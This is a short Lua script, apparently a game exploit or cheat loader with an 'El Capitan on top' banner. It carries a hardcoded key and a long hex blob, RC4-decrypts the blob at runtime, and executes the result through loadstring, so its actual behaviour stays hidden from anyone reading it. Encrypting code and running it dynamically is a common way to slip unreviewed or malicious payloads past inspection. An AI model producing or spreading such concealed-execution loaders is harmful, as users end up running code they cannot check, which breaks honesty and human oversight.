--[[ ⚓ El Capitan on top ]]
local k="ca92134f954d1c023c4e044dcc3f2942a1a9bd9eb3825f62207a2e098b85547a"
local d="9aebe77f9d93fc7858f00c07d88437aa364ffe29c252d14a9984e4c142fc038fa2952959d688f2ac01ab453aa0720a76368366d1a6ac92d2bf42cb217b7406c2d6790a5b9fd9dc0145367d511fe544312c2120a6c610f19f9f765c2c4756f03527e5ae5ddb925b75d458c39c4c5ef6f0296ae0e6bb02c5cba07b9ecc6eff9a6812d2fd0fffae4e3b2271c8a1c0b39ee221a3d588e3adad81af66df5db51e4dfb381e4a9926fd6a858c47eedc7159ad896bac0a17c262623c755c2f120a0ea2249f64b61c3b35951a330ffa3193562ebe6d02acd70b0b0ca0b6ec97937057b365b4510063b0c04d9cac28f0c37046de7a64db160fa148c96c532deb3ccc61126a0578eb9ce41ce7537203ab018302cce1a90bb33254e9a41801cebcad6a5f1b1531a3"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
